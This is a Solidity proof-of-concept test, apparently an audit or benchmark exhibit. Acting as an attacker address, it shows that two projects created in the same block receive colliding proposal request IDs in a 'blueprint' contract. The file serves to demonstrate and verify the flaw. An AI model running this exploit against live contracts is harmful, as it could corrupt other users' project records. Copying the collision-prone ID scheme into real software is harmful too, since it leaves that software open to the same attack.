// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        bytes32 pid1 = keccak256("project-one");
        bytes32 pid2 = keccak256("project-two");
        string memory base64RecParam = "eyJ0eXBlIjoiREEifQ==";
        string memory serverURL = "https://app.crestal.network";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, base64RecParam, serverURL);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, base64RecParam, serverURL);
        vm.stopPrank();

        assertEq(req1, req2, "request IDs should collide in same block");
        assertEq(blueprint.totalProposalRequest(), 2, "two proposal requests counted");

        (address solver1, bytes32 prop1, bytes32[] memory dep1) = blueprint.getProjectInfo(pid1);
        (address solver2, bytes32 prop2, bytes32[] memory dep2) = blueprint.getProjectInfo(pid2);
        dep1;
        dep2;

        assertEq(prop1, prop2, "projects share the same proposal request ID");
        assertEq(prop1, req1, "project proposal ID mismatch");
        assertEq(solver1, address(0), "solver1");
        assertEq(solver2, address(0), "solver2");
    }
}
